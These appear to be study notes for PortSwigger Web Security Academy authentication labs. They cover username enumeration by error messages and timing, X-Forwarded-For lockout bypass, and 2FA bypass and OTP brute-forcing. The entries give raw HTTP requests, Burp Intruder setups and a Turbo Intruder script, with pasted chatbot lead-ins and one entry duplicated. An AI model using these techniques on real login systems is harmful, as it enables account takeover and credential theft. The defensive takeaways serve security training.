### [PS-AUTH-01] Username enumeration via different responses

**Scenario:** The application's login endpoint leaks account existence through distinct authentication error messages—returning `Invalid username` when the account does not exist and `Incorrect password` when the username is valid. Combined with a lack of brute-force protections, this lets you enumerate a valid username first, brute-force its password, and access the target user's account page.

**Solution:**

1. With Burp Suite proxying traffic, browse to the login page and submit an arbitrary invalid username and password to capture a baseline `POST /login` request.
2. In Burp **Proxy > HTTP history**, send the `POST /login` request to **Intruder**, keep `password` static, set a **Sniper** payload position around `username`, and load the candidate usernames list:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

username=§invalid-username§&password=invalid

```

3. Sort the Intruder results by **Length** (or filter out `Invalid username`) to locate the outlier response that returns `Incorrect password`, then record that valid username.
4. Clear the payload position, set the enumerated username statically, place a **Sniper** payload position on `password`, and run the candidate passwords list—the matching password returns a `302` redirect instead of `200`, which you can use to log in and access `/my-account`:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

username=target-user&password=§invalid-password§

```

> **Key Takeaway:** Verbose authentication responses turn login forms into user-enumeration oracles and drastically cut the request volume needed for credential attacks. Return uniform error messages, lengths, and status codes on failed logins, and enforce rate limiting or account-protection controls.

---

### [PS-AUTH-02] Username enumeration via subtly different responses

**Scenario:** The application attempts to prevent username enumeration by returning visually similar error messages for invalid usernames and wrong passwords—for example, differing only by punctuation (`Invalid username or password.` vs. `Invalid username or password`) or a single character/whitespace. Combined with missing brute-force protections, comparing response details in Burp Intruder lets you identify a valid username, brute-force its password, and access the victim's account.

**Solution:**

1. With Burp Suite proxying traffic, submit an arbitrary invalid login to capture a baseline `POST /login` request.
2. In Burp **Proxy > HTTP history**, send the `POST /login` request to **Intruder**, set a **Sniper** payload position around `username`, and load the candidate usernames list:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

username=§invalid-username§&password=invalid

```

3. Use **Settings > Grep - Extract** to capture the error message text (or compare the **Length** column and diff the responses in **Comparer**). Look for the single subtle discrepancy—such as a missing trailing period, extra space, or slight wording change—to identify the valid username.
4. Clear the payload position, set the enumerated username statically, place a **Sniper** payload position on `password`, and run the candidate passwords list—the matching password returns a `302` redirect instead of `200`, which you can use to log in and access `/my-account`:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

username=target-user&password=§invalid-password§

```

> **Key Takeaway:** Cosmetic consistency in authentication errors is not enough if even a single byte, space, or punctuation mark differs between failure branches. Centralize failed-login handling so every invalid attempt returns the exact same template, byte length, and HTTP status code, backed by rate limiting.

---

### [PS-AUTH-03] Username enumeration via response timing

**Scenario:** The application returns identical error messages and status codes for failed logins, but performs a slower operation (such as checking a password hash) only when the username exists. Combined with weak IP-based brute-force protection that trusts the `X-Forwarded-For` header, measuring response times in Burp Intruder lets you identify a valid username, bypass IP blocking, brute-force its password, and access the victim's account.

**Solution:**

1. With Burp Suite proxying traffic, submit an arbitrary invalid login to capture a baseline `POST /login` request.
2. In Burp **Proxy > HTTP history**, send the `POST /login` request to **Intruder**, clear existing payload positions, and add a `X-Forwarded-For` header with a unique value per request to bypass IP-based lockouts.
3. Set the attack type to **Pitchfork**, add payload positions to both the `X-Forwarded-For` header and the `username` parameter, and include a long string in the `password` field to amplify the timing discrepancy:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
X-Forwarded-For: §1§
Content-Type: application/x-www-form-urlencoded

username=§invalid-username§&password=invalidpasswordthatisverylongtoincreasetimingdifference

```

4. Load a sequential numbers list for the `X-Forwarded-For` payload and the candidate usernames list for `username`. Run the attack, then enable the **Response received** and **Response completed** columns in the results window—the valid username will take noticeably longer to respond than the rest.
5. Keep the `X-Forwarded-For` payload position to maintain the IP-block bypass, set the enumerated username statically, move the second payload position to `password`, and run the attack with the candidate passwords list—the matching password returns a `302` redirect instead of `200`, which you can use to log in and access `/my-account`:

```http
POST /login HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
X-Forwarded-For: §1§
Content-Type: application/x-www-form-urlencoded

username=target-user&password=§invalid-password§

```

> **Key Takeaway:** Identical error messages are not enough if the backend takes a measurably different amount of time to reject valid versus invalid usernames. Always perform dummy password hashing for non-existent users to keep response times constant, and never trust client-supplied headers like `X-Forwarded-For` for rate-limiting decisions.

---

### [PS-AUTH-04] 2FA simple bypass

**Scenario:** The application prompts for a two-factor verification code after validating the username and password, but already issues a fully authenticated session immediately after the first login factor. Because protected endpoints do not verify whether the 2FA step was actually completed server-side, navigating directly to an authenticated page after submitting the victim's credentials bypasses 2FA entirely.

**Solution:**

1. Log in normally using your own valid credentials (`wiener:peter`) and complete the 2FA prompt using the code from the email client to observe the post-login destination URL (`/my-account`).
2. Log out, then log in using the victim's credentials (`carlos:montoya`). When redirected to the 2FA verification page (`/login2`), do **not** submit a code:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123

```

3. Manually change the URL path in your browser address bar from `/login2` to `/my-account` (or send a direct request with the active session cookie in Burp):

```http
GET /my-account HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123

```

4. Because the server never checks a `mfa_verified` state on `/my-account`, the page loads directly with the victim's authenticated session.

> **Key Takeaway:** Never issue a fully privileged session cookie after only the first authentication factor. Use a limited-scope pre-auth session prior to 2FA verification, enforce an explicit server-side `mfa_verified` check via centralized middleware on all protected routes, and upgrade the session only after the second factor succeeds.

---

Here is the summary for **2FA broken logic** formatted in your exact template:

---

### [PS-AUTH-05] 2FA broken logic

**Scenario:** The application does not bind the 2FA verification code to a server-side session or validate that the user submitting the code is the same user who passed the first login factor. Instead, it relies on a client-controlled `verify` cookie to decide whose 2FA code to generate and check. By triggering a code generation for the victim and brute-forcing the 4-digit code with no rate limiting, an attacker can log in as the victim without knowing their password.

**Solution:**

1. Log in normally using your own valid credentials (`wiener:peter`) and intercept the `GET /login2` request. Notice the `verify` cookie controls which user receives the 2FA code:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=wiener; session=abc123

```

2. Log out, then request `GET /login2` again while changing the `verify` cookie from `wiener` to `carlos`. This triggers the server to generate a fresh 4-digit 2FA code for the victim:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=carlos; session=abc123

```

3. Submit a dummy 2FA code on the form and intercept the `POST /login2` request in Burp Suite. Send it to **Intruder**, confirm `verify=carlos` is set, and mark the `mfa-code` parameter as the payload position:

```http
POST /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=carlos; session=abc123
Content-Type: application/x-www-form-urlencoded

mfa-code=§1234§

```

4. Configure a **Numbers** payload in Intruder (`0000` to `9999`, step `1`, min/max integer digits `4`) and run the attack. Because there is no brute-force protection, the valid code returns a `302 Found` redirect to `/my-account` (with a new authenticated session cookie for `carlos`). Right-click the `302` response, select **Show response in browser**, and load the URL to access the victim's account.

> **Key Takeaway:** Never rely on client-controlled cookies or parameters (like `verify=username`) to identify the user during 2FA verification. Bind every OTP strictly to the server-side pre-auth session created during password login, enforce strict rate limiting / account lockout / code expiration after failed attempts, and invalidate the code immediately after use or too many guesses.

---

Here is the complete, updated study note for **2FA broken logic** in your exact template—including the **Turbo Intruder** method and the **Burp Community Edition** warning so you have everything in one place:

---

### [PS-AUTH-06] 2FA broken logic

**Scenario:** The application does not bind the 2FA verification code to a server-side session or validate that the user submitting the code is the same user who passed the first login factor. Instead, it relies on a client-controlled `verify` cookie to decide whose 2FA code to generate and check. By triggering code generation for the victim and brute-forcing the 4-digit code with no rate limiting, an attacker can log in as the victim without knowing their password.

**Solution:**

1. Log in normally using your own valid credentials (`wiener:peter`) and intercept the `GET /login2` request. Notice the `verify` cookie controls which user receives the 2FA code:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=wiener; session=abc123

```

2. Log out, then request `GET /login2` again while changing the `verify` cookie from `wiener` to `carlos`. This triggers the server to generate a fresh 4-digit 2FA code for the victim:

```http
GET /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=carlos; session=abc123

```

3. Submit a dummy 2FA code on the form and intercept the `POST /login2` request in Burp Suite. **Warning:** Do **not** use standard Intruder in Burp Community Edition—heavy throttling pushes 10,000 requests to **2.5–4+ hours** and often times out the lab. Instead, right-click the request and send it to **Turbo Intruder** (or use `ffuf` / Python).
4. In Turbo Intruder's top request pane, confirm `verify=carlos` is set and replace the `mfa-code` value with `%s`:

```http
POST /login2 HTTP/1.1
Host: target.web-security-academy.net
Cookie: verify=carlos; session=abc123
Content-Type: application/x-www-form-urlencoded

mfa-code=%s

```

5. Use the following Python script in Turbo Intruder to enumerate all zero-padded 4-digit codes (`0000`–`9999`) with modest concurrency so you don't overload the lab server:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=5,
        requestsPerConnection=100,
        pipeline=False
    )

    for i in range(10000):
        code = str(i).zfill(4)
        engine.queue(target.req, code)

def handleResponse(req, interesting):
    if req.status != 200 or 'Invalid' not in req.response:
        table.add(req)

```

6. Click **Attack**. When the valid code hits, it returns a `302 Found` redirect to `/my-account` (with a new authenticated session cookie for `carlos`). Right-click the `302` response, select **Show response in browser**, and load the URL to access the victim's account.

> **Key Takeaway:** Never rely on client-controlled cookies or parameters (like `verify=username`) to identify the user during 2FA verification. Bind every OTP strictly to the server-side pre-auth session created during password login, enforce strict rate limiting / account lockout / code expiration after failed attempts, and invalidate the code immediately after use or too many guesses.

> **Tooling Note:** For any 10k+ brute-force attack on Burp Community Edition (or eWPTv2), skip standard Intruder and go straight to **Turbo Intruder** (with `concurrentConnections=5`–`10`) or `ffuf`.